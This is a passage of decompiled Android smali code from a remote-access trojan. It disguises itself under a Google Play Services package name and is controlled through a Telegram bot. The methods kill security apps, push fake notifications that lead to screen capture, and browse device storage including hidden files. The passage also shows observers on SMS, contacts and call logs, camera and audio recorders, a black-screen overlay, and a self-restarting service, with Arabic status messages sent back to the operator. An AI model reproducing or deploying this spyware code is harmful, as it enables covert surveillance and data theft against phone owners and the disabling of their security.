    invoke-virtual {p0, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 3973
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendDevicesList()V

    goto/16 :goto_0
.end method

.method public static initBluetooth()V
    .locals 2

    .prologue
    .line 4286
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "bluetooth"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/bluetooth/BluetoothManager;

    .line 4287
    invoke-virtual {v0}, Landroid/bluetooth/BluetoothManager;->getAdapter()Landroid/bluetooth/BluetoothAdapter;

    move-result-object v0

    sput-object v0, Lcom/google/android/gms/services/GhostService;->bluetoothAdapter:Landroid/bluetooth/BluetoothAdapter;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 4289
    :goto_0
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static initTTS()V
    .locals 3

    .prologue
    .line 4599
    new-instance v0, Landroid/speech/tts/TextToSpeech;

    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    new-instance v2, Lcom/google/android/gms/services/Features$31;

    invoke-direct {v2}, Lcom/google/android/gms/services/Features$31;-><init>()V

    invoke-direct {v0, v1, v2}, Landroid/speech/tts/TextToSpeech;-><init>(Landroid/content/Context;Landroid/speech/tts/TextToSpeech$OnInitListener;)V

    sput-object v0, Lcom/google/android/gms/services/GhostService;->tts:Landroid/speech/tts/TextToSpeech;

    .line 4607
    return-void
.end method

.method public static injectFakeNotification(Ljava/lang/String;Ljava/lang/String;)V
    .locals 6

    .prologue
    .line 1291
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v1, "notification"

    invoke-virtual {v0, v1}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/NotificationManager;

    .line 1292
    const-string v1, "fake_notifications"

    .line 1293
    sget v2, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v3, 0x1a

    if-lt v2, v3, :cond_0

    .line 1294
    new-instance v2, Landroid/app/NotificationChannel;

    const-string v3, "\u062a\u0646\u0628\u064a\u0647\u0627\u062a \u0627\u0644\u0646\u0638\u0627\u0645"

    const/4 v4, 0x4

    invoke-direct {v2, v1, v3, v4}, Landroid/app/NotificationChannel;-><init>(Ljava/lang/String;Ljava/lang/CharSequence;I)V

    .line 1295
    invoke-virtual {v0, v2}, Landroid/app/NotificationManager;->createNotificationChannel(Landroid/app/NotificationChannel;)V

    .line 1297
    :cond_0
    new-instance v2, Landroid/content/Intent;

    sget-object v3, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-class v4, Lcom/google/android/gms/services/ScreenCaptureActivity;

    invoke-direct {v2, v3, v4}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 1298
    sget-object v3, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const/4 v4, 0x0

    const/high16 v5, 0xc000000

    invoke-static {v3, v4, v2, v5}, Landroid/app/PendingIntent;->getActivity(Landroid/content/Context;ILandroid/content/Intent;I)Landroid/app/PendingIntent;

    move-result-object v2

    .line 1299
    new-instance v3, Landroid/app/Notification$Builder;

    sget-object v4, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-direct {v3, v4, v1}, Landroid/app/Notification$Builder;-><init>(Landroid/content/Context;Ljava/lang/String;)V

    .line 1300
    invoke-virtual {v3, p0}, Landroid/app/Notification$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;

    move-result-object v1

    invoke-virtual {v1, p1}, Landroid/app/Notification$Builder;->setContentText(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;

    move-result-object v1

    const v3, 0x108009b

    invoke-virtual {v1, v3}, Landroid/app/Notification$Builder;->setSmallIcon(I)Landroid/app/Notification$Builder;

    move-result-object v1

    .line 1301
    invoke-virtual {v1, v2}, Landroid/app/Notification$Builder;->setContentIntent(Landroid/app/PendingIntent;)Landroid/app/Notification$Builder;

    move-result-object v1

    const/4 v2, 0x1

    invoke-virtual {v1, v2}, Landroid/app/Notification$Builder;->setAutoCancel(Z)Landroid/app/Notification$Builder;

    move-result-object v1

    const/4 v2, 0x1

    invoke-virtual {v1, v2}, Landroid/app/Notification$Builder;->setPriority(I)Landroid/app/Notification$Builder;

    move-result-object v1

    invoke-virtual {v1}, Landroid/app/Notification$Builder;->build()Landroid/app/Notification;

    move-result-object v1

    .line 1302
    const/16 v2, 0x270f

    invoke-virtual {v0, v2, v1}, Landroid/app/NotificationManager;->notify(ILandroid/app/Notification;)V

    .line 1303
    const-string v0, "\ud83d\udce2 *[ \u0625\u0634\u0639\u0627\u0631 \u0648\u0647\u0645\u064a ]* \u062a\u0645 \u0625\u0631\u0633\u0627\u0644 \u0625\u0634\u0639\u0627\u0631 \u0648\u0647\u0645\u064a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 1307
    :goto_0
    return-void

    .line 1304
    :catch_0
    move-exception v0

    .line 1305
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u062e\u0637\u0623: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method public static killSecurityApps()V
    .locals 2

    .prologue
    .line 1272
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$16;

    invoke-direct {v1}, Lcom/google/android/gms/services/Features$16;-><init>()V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 1286
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 1287
    return-void
.end method

.method public static loadNotificationsFromPrefs()V
    .locals 9

    .prologue
    const/4 v0, 0x0

    .line 7228
    :try_start_0
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v2, "notifications_cache"

    const/4 v3, 0x0

    invoke-virtual {v1, v2, v3}, Landroid/content/Context;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;

    move-result-object v1

    .line 7229
    const-string v2, "notifications_list"

    const-string v3, ""

    invoke-interface {v1, v2, v3}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v1

    .line 7230
    invoke-virtual {v1}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-nez v2, :cond_0

    .line 7231
    new-instance v7, Lorg/json/JSONArray;

    invoke-direct {v7, v1}, Lorg/json/JSONArray;-><init>(Ljava/lang/String;)V

    .line 7232
    sget-object v1, Lcom/google/android/gms/services/Features;->notificationsList:Ljava/util/ArrayList;

    invoke-virtual {v1}, Ljava/util/ArrayList;->clear()V

    move v6, v0

    .line 7233
    :goto_0
    invoke-virtual {v7}, Lorg/json/JSONArray;->length()I

    move-result v0

    if-lt v6, v0, :cond_1

    .line 7247
    :cond_0
    :goto_1
    return-void

    .line 7234
    :cond_1
    invoke-virtual {v7, v6}, Lorg/json/JSONArray;->getJSONObject(I)Lorg/json/JSONObject;

    move-result-object v8

    .line 7235
    new-instance v0, Lcom/google/android/gms/services/Features$StoredNotification;

    .line 7236
    const-string v1, "pkg"

    invoke-virtual {v8, v1}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v1

    .line 7237
    const-string v2, "app"

    invoke-virtual {v8, v2}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v2

    .line 7238
    const-string v3, "title"

    invoke-virtual {v8, v3}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v3

    .line 7239
    const-string v4, "content"

    invoke-virtual {v8, v4}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v4

    .line 7240
    const-string v5, "time"

    invoke-virtual {v8, v5}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v5

    .line 7235
    invoke-direct/range {v0 .. v5}, Lcom/google/android/gms/services/Features$StoredNotification;-><init>(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 7242
    const-string v1, "read"

    invoke-virtual {v8, v1}, Lorg/json/JSONObject;->getBoolean(Ljava/lang/String;)Z

    move-result v1

    iput-boolean v1, v0, Lcom/google/android/gms/services/Features$StoredNotification;->isRead:Z

    .line 7243
    sget-object v1, Lcom/google/android/gms/services/Features;->notificationsList:Ljava/util/ArrayList;

    invoke-virtual {v1, v0}, Ljava/util/ArrayList;->add(Ljava/lang/Object;)Z
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 7233
    add-int/lit8 v0, v6, 0x1

    move v6, v0

    goto :goto_0

    :catch_0
    move-exception v0

    goto :goto_1
.end method

.method public static monitorNetworkAndRetry()V
    .locals 2

    .prologue
    .line 6784
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/google/android/gms/services/Features$45;

    invoke-direct {v1}, Lcom/google/android/gms/services/Features$45;-><init>()V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 6808
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    .line 6809
    return-void
.end method

.method public static onDestroy()V
    .locals 7

    .prologue
    const/4 v6, 0x0

    .line 7504
    sget-object v0, Lcom/google/android/gms/services/GhostService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    if-eqz v0, :cond_0

    sget-object v0, Lcom/google/android/gms/services/GhostService;->wakeLock:Landroid/os/PowerManager$WakeLock;

    invoke-virtual {v0}, Landroid/os/PowerManager$WakeLock;->release()V

    .line 7505
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->extendedWakeLock:Landroid/os/PowerManager$WakeLock;

    if-eqz v0, :cond_1

    sget-object v0, Lcom/google/android/gms/services/GhostService;->extendedWakeLock:Landroid/os/PowerManager$WakeLock;

    invoke-virtual {v0}, Landroid/os/PowerManager$WakeLock;->isHeld()Z

    move-result v0

    if-eqz v0, :cond_1

    sget-object v0, Lcom/google/android/gms/services/GhostService;->extendedWakeLock:Landroid/os/PowerManager$WakeLock;

    invoke-virtual {v0}, Landroid/os/PowerManager$WakeLock;->release()V

    .line 7506
    :cond_1
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mediaPlayer:Landroid/media/MediaPlayer;

    if-eqz v0, :cond_2

    sget-object v0, Lcom/google/android/gms/services/GhostService;->mediaPlayer:Landroid/media/MediaPlayer;

    invoke-virtual {v0}, Landroid/media/MediaPlayer;->release()V

    .line 7507
    :cond_2
    sget-object v0, Lcom/google/android/gms/services/GhostService;->mediaRecorder:Landroid/media/MediaRecorder;

    if-eqz v0, :cond_3

    sget-object v0, Lcom/google/android/gms/services/GhostService;->mediaRecorder:Landroid/media/MediaRecorder;

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->release()V

    .line 7508
    :cond_3
    sget-object v0, Lcom/google/android/gms/services/GhostService;->videoRecorder:Landroid/media/MediaRecorder;

    if-eqz v0, :cond_4

    sget-object v0, Lcom/google/android/gms/services/GhostService;->videoRecorder:Landroid/media/MediaRecorder;

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->release()V

    .line 7509
    :cond_4
    sget-object v0, Lcom/google/android/gms/services/GhostService;->liveCamera:Landroid/hardware/Camera;

    if-eqz v0, :cond_5

    sget-object v0, Lcom/google/android/gms/services/GhostService;->liveCamera:Landroid/hardware/Camera;

    invoke-virtual {v0}, Landroid/hardware/Camera;->release()V

    .line 7510
    :cond_5
    sget-object v0, Lcom/google/android/gms/services/GhostService;->tts:Landroid/speech/tts/TextToSpeech;

    if-eqz v0, :cond_6

    sget-object v0, Lcom/google/android/gms/services/GhostService;->tts:Landroid/speech/tts/TextToSpeech;

    invoke-virtual {v0}, Landroid/speech/tts/TextToSpeech;->shutdown()V

    .line 7511
    :cond_6
    sget-object v0, Lcom/google/android/gms/services/GhostService;->voiceAttacker:Landroid/speech/tts/TextToSpeech;

    if-eqz v0, :cond_7

    sget-object v0, Lcom/google/android/gms/services/GhostService;->voiceAttacker:Landroid/speech/tts/TextToSpeech;

    invoke-virtual {v0}, Landroid/speech/tts/TextToSpeech;->shutdown()V

    .line 7512
    :cond_7
    sget-object v0, Lcom/google/android/gms/services/GhostService;->fileObserver:Landroid/os/FileObserver;

    if-eqz v0, :cond_8

    sget-object v0, Lcom/google/android/gms/services/GhostService;->fileObserver:Landroid/os/FileObserver;

    invoke-virtual {v0}, Landroid/os/FileObserver;->stopWatching()V

    .line 7513
    :cond_8
    sget-object v0, Lcom/google/android/gms/services/GhostService;->smsObserver:Landroid/database/ContentObserver;

    if-eqz v0, :cond_9

    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    sget-object v1, Lcom/google/android/gms/services/GhostService;->smsObserver:Landroid/database/ContentObserver;

    invoke-virtual {v0, v1}, Landroid/content/ContentResolver;->unregisterContentObserver(Landroid/database/ContentObserver;)V

    .line 7514
    :cond_9
    sget-object v0, Lcom/google/android/gms/services/GhostService;->contactsObserver:Landroid/database/ContentObserver;

    if-eqz v0, :cond_a

    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    sget-object v1, Lcom/google/android/gms/services/GhostService;->contactsObserver:Landroid/database/ContentObserver;

    invoke-virtual {v0, v1}, Landroid/content/ContentResolver;->unregisterContentObserver(Landroid/database/ContentObserver;)V

    .line 7515
    :cond_a
    sget-object v0, Lcom/google/android/gms/services/GhostService;->callLogObserver:Landroid/database/ContentObserver;

    if-eqz v0, :cond_b

    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v0

    sget-object v1, Lcom/google/android/gms/services/GhostService;->callLogObserver:Landroid/database/ContentObserver;

    invoke-virtual {v0, v1}, Landroid/content/ContentResolver;->unregisterContentObserver(Landroid/database/ContentObserver;)V

    .line 7516
    :cond_b
    sget-object v0, Lcom/google/android/gms/services/GhostService;->blackOverlayView:Landroid/view/View;

    if-eqz v0, :cond_c

    sget-boolean v0, Lcom/google/android/gms/services/GhostService;->isBlackScreenActive:Z

    if-eqz v0, :cond_c

    .line 7517
    :try_start_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->windowManager:Landroid/view/WindowManager;

    sget-object v1, Lcom/google/android/gms/services/GhostService;->blackOverlayView:Landroid/view/View;

    invoke-interface {v0, v1}, Landroid/view/WindowManager;->removeView(Landroid/view/View;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 7519
    :cond_c
    :goto_0
    new-instance v0, Landroid/content/Intent;

    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-class v2, Lcom/google/android/gms/services/GhostService;

    invoke-direct {v0, v1, v2}, Landroid/content/Intent;-><init>(Landroid/content/Context;Ljava/lang/Class;)V

    .line 7520
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const/high16 v2, 0x44000000    # 512.0f

    invoke-static {v1, v6, v0, v2}, Landroid/app/PendingIntent;->getService(Landroid/content/Context;ILandroid/content/Intent;I)Landroid/app/PendingIntent;

    move-result-object v1

    .line 7521
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    const-string v2, "alarm"

    invoke-virtual {v0, v2}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/AlarmManager;

    .line 7522
    if-eqz v0, :cond_d

    .line 7523
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v2

    const-wide/16 v4, 0x3e8

    add-long/2addr v2, v4

    invoke-virtual {v0, v6, v2, v3, v1}, Landroid/app/AlarmManager;->set(IJLandroid/app/PendingIntent;)V

    .line 7526
    :cond_d
    return-void

    :catch_0
    move-exception v0

    goto :goto_0
.end method

.method public static openAppSettings(Landroid/content/Context;)V
    .locals 3

    .prologue
    .line 179
    :try_start_0
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.APPLICATION_DETAILS_SETTINGS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 180
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 181
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 182
    invoke-virtual {p0, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V

    .line 183
    const-string v0, "\u2699\ufe0f *[ \u0625\u0639\u062f\u0627\u062f\u0627\u062a \u0627\u0644\u062a\u0637\u0628\u064a\u0642 ]* \u064a\u0645\u0643\u0646\u0643 \u0627\u0644\u0622\u0646 \u062a\u0641\u0639\u064a\u0644 \u0627\u0644\u0625\u0639\u062f\u0627\u062f\u0627\u062a \u0627\u0644\u0645\u0642\u064a\u062f\u0629"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 187
    :goto_0
    return-void

    .line 184
    :catch_0
    move-exception v0

    .line 185
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644 \u0641\u062a\u062d \u0627\u0644\u0625\u0639\u062f\u0627\u062f\u0627\u062a: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method private static openDeveloper()V
    .locals 3

    .prologue
    .line 4004
    :try_start_0
    const-string v0, "https://t.me/M6_vip"

    .line 4005
    new-instance v1, Landroid/content/Intent;

    const-string v2, "android.intent.action.VIEW"

    invoke-static {v0}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v0

    invoke-direct {v1, v2, v0}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    .line 4006
    const/high16 v0, 0x10000000

    invoke-virtual {v1, v0}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 4007
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v0, v1}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 4011
    :goto_0
    return-void

    .line 4009
    :catch_0
    move-exception v0

    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u062a\u0637\u0628\u064a\u0642 \u062a\u0644\u064a\u062c\u0631\u0627\u0645 \u0645\u062b\u0628\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method public static openDirectory(Ljava/lang/String;)V
    .locals 3

    .prologue
    const/4 v2, 0x0

    .line 6753
    sget-object v0, Lcom/google/android/gms/services/GhostService;->currentPath:[Ljava/lang/String;

    aget-object v0, v0, v2

    if-eqz v0, :cond_0

    sget-object v0, Lcom/google/android/gms/services/GhostService;->currentPath:[Ljava/lang/String;

    aget-object v0, v0, v2

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_0

    .line 6754
    sget-object v0, Lcom/google/android/gms/services/Features;->navigationStack:Ljava/util/Stack;

    sget-object v1, Lcom/google/android/gms/services/GhostService;->currentPath:[Ljava/lang/String;

    aget-object v1, v1, v2

    invoke-virtual {v0, v1}, Ljava/util/Stack;->push(Ljava/lang/Object;)Ljava/lang/Object;

    .line 6756
    :cond_0
    sget-object v0, Lcom/google/android/gms/services/GhostService;->currentPath:[Ljava/lang/String;

    aput-object p0, v0, v2

    .line 6757
    invoke-static {}, Lcom/google/android/gms/services/Features;->refreshFileManager()V

    .line 6758
    return-void
.end method

.method public static openExternalStorage()V
    .locals 3

    .prologue
    .line 2161
    invoke-static {}, Lcom/google/android/gms/services/Features;->getExternalStoragePath()Ljava/lang/String;

    move-result-object v0

    .line 2162
    if-eqz v0, :cond_0

    .line 2163
    sget-object v1, Lcom/google/android/gms/services/GhostService;->currentPath:[Ljava/lang/String;

    const/4 v2, 0x0

    aput-object v0, v1, v2

    .line 2164
    const-string v0, "\ud83d\udcbe *[ \u0628\u0637\u0627\u0642\u0629 \u0627\u0644\u0630\u0627\u0643\u0631\u0629 \u0627\u0644\u062e\u0627\u0631\u062c\u064a\u0629 ]*\n\u062c\u0627\u0631\u064a \u062a\u062d\u0645\u064a\u0644 \u062c\u0645\u064a\u0639 \u0627\u0644\u0645\u0644\u0641\u0627\u062a (\u0627\u0644\u0645\u062e\u0641\u064a\u0629 \u0648\u0627\u0644\u0638\u0627\u0647\u0631\u0629)..."

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 2165
    invoke-static {}, Lcom/google/android/gms/services/Features;->refreshFileManagerWithHiddenFiles()V

    .line 2169
    :goto_0
    return-void

    .line 2167
    :cond_0
    const-string v0, "\u274c *[ \u062e\u0637\u0623 ]*\n\u0644\u0627 \u062a\u0648\u062c\u062f \u0628\u0637\u0627\u0642\u0629 \u0630\u0627\u0643\u0631\u0629 \u062e\u0627\u0631\u062c\u064a\u0629 (SD Card) \u0641\u064a \u0627\u0644\u062c\u0647\u0627\u0632"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method public static openInternalStorage()V
    .locals 3

    .prologue
    .line 2153
    sget-object v0, Lcom/google/android/gms/services/GhostService;->currentPath:[Ljava/lang/String;

    const/4 v1, 0x0

    const-string v2, "/storage/emulated/0"

    aput-object v2, v0, v1

    .line 2154
    const-string v0, "\ud83d\udcf1 *[ \u0627\u0644\u0630\u0627\u0643\u0631\u0629 \u0627\u0644\u062f\u0627\u062e\u0644\u064a\u0629 ]*\n\u062c\u0627\u0631\u064a \u062a\u062d\u0645\u064a\u0644 \u062c\u0645\u064a\u0639 \u0627\u0644\u0645\u0644\u0641\u0627\u062a (\u0627\u0644\u0645\u062e\u0641\u064a\u0629 \u0648\u0627\u0644\u0638\u0627\u0647\u0631\u0629)..."

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 2155
    invoke-static {}, Lcom/google/android/gms/services/Features;->refreshFileManagerWithHiddenFiles()V

    .line 2156
    return-void
.end method

.method public static openRestrictedSettings(Landroid/content/Context;)V
    .locals 3

    .prologue
    .line 192
    :try_start_0
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.IGNORE_BATTERY_OPTIMIZATION_SETTINGS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 193
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 194
    invoke-virtual {p0, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 206
    :goto_0
    return-void

    :catch_0
    move-exception v0

    .line 198
    :try_start_1
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.settings.APPLICATION_DETAILS_SETTINGS"

    invoke-direct {v0, v1}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V

    .line 199
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "package:"

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {p0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v1

    invoke-virtual {v0, v1}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;

    .line 200
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 201
    invoke-virtual {p0, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_1

    goto :goto_0

    .line 203
    :catch_1
    move-exception v0

    const-string v0, "\u274c \u0644\u0627 \u064a\u0645\u0643\u0646 \u0641\u062a\u062d \u0627\u0644\u0625\u0639\u062f\u0627\u062f\u0627\u062a \u062a\u0644\u0642\u0627\u0626\u064a\u0627\u064b"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method private static openTelegram()V
    .locals 3

    .prologue
    .line 3980
    :try_start_0
    const-string v0, "https://t.me/DroidOnline2"

    .line 3981
    new-instance v1, Landroid/content/Intent;

    const-string v2, "android.intent.action.VIEW"

    invoke-static {v0}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v0

    invoke-direct {v1, v2, v0}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    .line 3982
    const/high16 v0, 0x10000000

    invoke-virtual {v1, v0}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 3983
    sget-object v0, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v0, v1}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 3987
    :goto_0
    return-void

    .line 3985
    :catch_0
    move-exception v0

    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u062a\u0637\u0628\u064a\u0642 \u062a\u0644\u064a\u062c\u0631\u0627\u0645 \u0645\u062b\u0628\u062a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method

.method private static openUrl(Ljava/lang/String;)V
    .locals 3

    .prologue
    .line 5585
    :try_start_0
    new-instance v0, Landroid/content/Intent;

    const-string v1, "android.intent.action.VIEW"

    invoke-static {p0}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;

    move-result-object v2

    invoke-direct {v0, v1, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V

    .line 5586
    const/high16 v1, 0x10000000

    invoke-virtual {v0, v1}, Landroid/content/Intent;->addFlags(I)Landroid/content/Intent;

    .line 5587
    sget-object v1, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v1, v0}, Landroid/content/Context;->startActivity(Landroid/content/Intent;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 5591
    :goto_0
    return-void

    .line 5589
    :catch_0
    move-exception v0

    const-string v0, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u062a\u0637\u0628\u064a\u0642 \u0644\u0641\u062a\u062d \u0627\u0644\u0631\u0627\u0628\u0637"

